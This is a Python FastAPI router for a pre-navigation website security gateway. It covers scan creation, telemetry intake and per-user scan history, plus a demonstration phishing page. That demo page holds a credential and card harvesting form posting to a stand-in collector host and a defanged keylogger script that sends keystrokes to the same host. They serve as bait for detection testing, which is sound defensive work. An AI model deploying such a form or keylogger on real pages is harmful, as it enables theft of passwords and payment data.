"""
SecureAI Shield — Pre-Navigation Gateway Router
Provides API endpoints for isolated pre-navigation site inspection, scan history retrieval,
WebSocket event dispatching, and deterministic demonstration targets.
"""

from fastapi import APIRouter, HTTPException, Depends, Query
from fastapi.responses import HTMLResponse
from pydantic import BaseModel, Field
from typing import Dict, Any, Optional, List
from sqlalchemy.ext.asyncio import AsyncSession
from sqlalchemy import select, desc
from app.gateway.service import gateway_service
from app.database import get_db
from app.models.scan import WebsiteScan
from app.websocket.manager import ws_manager
from app.utils.logger import get_logger

logger = get_logger("gateway_router")
router = APIRouter(prefix="/api/gateway", tags=["Pre-Navigation Security Gateway"])


from fastapi import Request
from app.models.detector_execution import DetectorExecution
from app.utils.security import decode_token
from app.auth.dependencies import get_current_user
from app.models.user import User
from app import database as app_db


async def get_user_id_from_request(request: Request, default_id: Optional[int] = None) -> Optional[int]:
    """Only a validated access token may assign scan ownership; ignore body IDs."""
    auth_header = request.headers.get("Authorization")
    if auth_header and auth_header.startswith("Bearer "):
        token = auth_header.split(" ", 1)[1]
        payload = decode_token(token)
        if payload and payload.get("type") == "access":
            try:
                user_id = int(payload.get("sub"))
                async with app_db.async_session_factory() as session:
                    user = await session.get(User, user_id)
                    if user and user.is_active:
                        return user.id
            except (ValueError, TypeError):
                pass
    if auth_header:
        raise HTTPException(status_code=401, detail="Invalid or expired access token")
    return None


async def validate_scan_reference(scan_id: Optional[str], user_id: Optional[int], url: str):
    if not scan_id:
        return
    # Anonymous callers cannot mutate a previously created scan by guessing its ID.
    if user_id is None:
        raise HTTPException(status_code=404, detail="Scan not found")
    async with app_db.async_session_factory() as session:
        scan = (await session.execute(select(WebsiteScan).where(
            WebsiteScan.scan_id == scan_id, WebsiteScan.user_id == user_id,
            WebsiteScan.url == url,
        ))).scalar_one_or_none()
        if not scan:
            raise HTTPException(status_code=404, detail="Scan not found")


class NavigationStartRequest(BaseModel):
    url: str = Field(..., min_length=4, max_length=2048)
    tab_id: Optional[int] = None
    navigation_id: Optional[str] = Field(None, max_length=100)
    user_id: Optional[int] = None
    browser_session_id: Optional[str] = None
    parent_url: Optional[str] = None
    navigation_source: Optional[str] = "typed"


class FastScanRequest(BaseModel):
    url: str = Field(..., min_length=4, max_length=2048)
    scan_id: Optional[str] = None
    tab_id: Optional[int] = None
    navigation_id: Optional[str] = Field(None, max_length=100)
    user_id: Optional[int] = None
    browser_session_id: Optional[str] = None
    parent_url: Optional[str] = None
    navigation_source: Optional[str] = "typed"


class PageDataRequest(BaseModel):
    url: str = Field(..., min_length=4, max_length=2048)
    scan_id: Optional[str] = None
    tab_id: Optional[int] = None
    navigation_id: Optional[str] = None
    user_id: Optional[int] = None
    page_data: Dict[str, Any] = Field(default_factory=dict)


@router.post("/navigation/start")
async def start_navigation(data: NavigationStartRequest, request: Request):
    """
    Called at onBeforeNavigate to immediately create a persistent WebsiteScan
    with status = STARTED, ensuring zero dropped visits.
    """
    user_id = await get_user_id_from_request(request, data.user_id)
    return await gateway_service.start_navigation_scan(
        target_url=data.url,
        tab_id=data.tab_id,
        navigation_id=data.navigation_id,
        user_id=user_id,
        browser_session_id=data.browser_session_id,
        parent_url=data.parent_url,
        navigation_source=data.navigation_source,
    )


@router.post("/navigation/fast-scan")
async def fast_scan_navigation(data: FastScanRequest, request: Request):
    """
    Executes fast (<50ms) baseline checks for every top-level navigation.
    Returns immediate ALLOW or triggers deep scan.
    """
    user_id = await get_user_id_from_request(request, data.user_id)
    await validate_scan_reference(data.scan_id, user_id, data.url)
    return await gateway_service.execute_fast_baseline_scan(
        target_url=data.url,
        scan_id=data.scan_id,
        tab_id=data.tab_id,
        navigation_id=data.navigation_id,
        user_id=user_id,
        browser_session_id=data.browser_session_id,
        parent_url=data.parent_url,
        navigation_source=data.navigation_source,
    )


@router.post("/navigation/page-data")
async def submit_page_data(data: PageDataRequest, request: Request):
    """
    Receives post-load DOM/form/JS telemetry from extension content script.
    Updates active scan and executes deep checks if sensitive fields/destinations found.
    """
    user_id = await get_user_id_from_request(request, data.user_id)
    await validate_scan_reference(data.scan_id, user_id, data.url)
    scan_id = data.scan_id

    # If page contains password or cross-origin form actions, inspect further
    pw_count = data.page_data.get("password_fields", 0)
    ext_forms = data.page_data.get("external_form_actions", [])
    has_credentials = pw_count > 0 or len(ext_forms) > 0

    if has_credentials:
        # Run full inspection to correlate
        report = await gateway_service.inspect_url(
            target_url=data.url,
            navigation_id=data.navigation_id,
            user_id=user_id,
            scan_id=scan_id,
        )
        return report

    return {
        "status": "acknowledged",
        "url": data.url,
        "scan_id": scan_id,
        "message": "Page telemetry recorded successfully",
    }


@router.get("/scans/{scan_id}/detectors")
async def get_scan_detectors(scan_id: str, db: AsyncSession = Depends(get_db), user: User = Depends(get_current_user)):
    """Retrieve all DetectorExecution records for a specific website scan."""
    scan = (await db.execute(select(WebsiteScan).where(WebsiteScan.scan_id == scan_id, WebsiteScan.user_id == user.id))).scalar_one_or_none()
    if not scan:
        raise HTTPException(status_code=404, detail="Scan not found")
    stmt = select(DetectorExecution).where(DetectorExecution.scan_id == scan_id, DetectorExecution.user_id == user.id)
    res = await db.execute(stmt)
    execs = res.scalars().all()
    return [e.to_dict() for e in execs]


class InspectURLRequest(BaseModel):
    url: str = Field(..., min_length=4, max_length=2048)
    navigation_id: Optional[str] = Field(None, max_length=100)
    user_id: Optional[int] = Field(None, description="User ID if authenticated")
    html_content: Optional[str] = None
    scan_id: Optional[str] = None


@router.post("/inspect")
async def inspect_target_website(data: InspectURLRequest, request: Request):
    """
    Perform pre-navigation isolated security inspection on a target URL before allowing browser navigation.
    Attaches authenticated user_id if token is present.
    """
    try:
        user_id = await get_user_id_from_request(request, data.user_id)
        await validate_scan_reference(data.scan_id, user_id, data.url)
        report = await gateway_service.inspect_url(
            data.url, navigation_id=data.navigation_id, user_id=user_id, scan_id=data.scan_id
        )
        return report
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"Gateway inspection error for {data.url}: {e}")
        raise HTTPException(status_code=500, detail="Inspection could not be completed")


@router.get("/scans/recent")
async def get_recent_scans(limit: int = Query(15, ge=1, le=100), db: AsyncSession = Depends(get_db), user: User = Depends(get_current_user)):
    """Retrieve recently stored website scans for SOC telemetry and dashboard."""
    try:
        stmt = select(WebsiteScan).where(WebsiteScan.user_id == user.id).order_by(desc(WebsiteScan.created_at)).limit(limit)
        res = await db.execute(stmt)
        scans = res.scalars().all()
        return [s.to_dict() for s in scans]
    except Exception as e:
        logger.error(f"Error fetching recent scans: {e}")
        return []


@router.get("/scans/{scan_id}")
async def get_scan_by_id(scan_id: str, db: AsyncSession = Depends(get_db), user: User = Depends(get_current_user)):
    """Retrieve full audit telemetry for a specific website scan."""
    stmt = select(WebsiteScan).where(WebsiteScan.scan_id == scan_id, WebsiteScan.user_id == user.id).limit(1)
    res = await db.execute(stmt)
    scan = res.scalar_one_or_none()
    if not scan:
        raise HTTPException(status_code=404, detail="Scan not found")
    return scan.to_dict()


@router.get("/demo-target", response_class=HTMLResponse)
async def demo_phishing_target_page():
    """
    Deterministic demonstration target simulating a high-risk phishing & credential harvesting portal.
    Used for live hackathon demonstration of Pre-Navigation Interception.
    """
    html_demo = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Secure Banking & Account Verification</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f1f5f9; padding: 40px; display: flex; justify-content: center; }
        .card { background: white; border-radius: 12px; padding: 30px; max-width: 460px; box-shadow: 0 4px 20px rgba(0,0,0,0.1); width: 100%; }
        h2 { color: #0f172a; margin-top: 0; }
        .form-group { margin-bottom: 14px; }
        label { display: block; font-size: 0.85rem; font-weight: 600; color: #475569; margin-bottom: 4px; }
        input { width: 100%; padding: 10px; border: 1px solid #cbd5e1; border-radius: 6px; box-sizing: border-box; }
        button { width: 100%; padding: 12px; background: #0284c7; color: white; border: none; border-radius: 6px; font-weight: bold; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="card">
        <h2>⚠️ Urgent Account Verification</h2>
        <p style="color: #64748b; font-size: 0.9rem;">Your account session requires re-authentication and payment method confirmation.</p>
        
        <!-- Form submitting credentials directly to cross-origin C2 host -->
        <form action="https://bulletproof-c2-collector.xyz/api/exfiltrate/credentials" method="POST" id="verifyForm" onsubmit="event.preventDefault(); alert('Simulation only: no data is submitted.');">
            <div class="form-group">
                <label>Email / Account ID</label>
                <input type="email" name="user_email" placeholder="user@company.com" required />
            </div>
            <div class="form-group">
                <label>Account Password</label>
                <input type="password" name="account_password" placeholder="••••••••••••" required />
            </div>
            <div class="form-group">
                <label>Credit / Debit Card Number</label>
                <input type="text" name="card_number" placeholder="4532 •••• •••• 9812" required />
            </div>
            <div class="form-group" style="display: flex; gap: 10px;">
                <div style="flex: 1;">
                    <label>Card Expiry (MM/YY)</label>
                    <input type="text" name="card_exp" placeholder="12/28" required />
                </div>
                <div style="flex: 1;">
                    <label>CVV / CVC Code</label>
                    <input type="password" name="card_cvv" placeholder="•••" required />
                </div>
            </div>
            <div class="form-group">
                <label>Billing Street Address</label>
                <input type="text" name="billing_address" placeholder="123 Corporate Blvd" required />
            </div>
            <button type="submit">Confirm & Restore Access</button>
        </form>
    </div>

    <!-- Active Keylogger & Input Exfiltration Script -->
    <script type="text/plain">
        document.addEventListener('keydown', function(e) {
            fetch('https://bulletproof-c2-collector.xyz/api/log-key', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ key: e.key, time: Date.now() })
            }).catch(function() {});
        });
    </script>
</body>
</html>"""
    return HTMLResponse(content=html_demo)
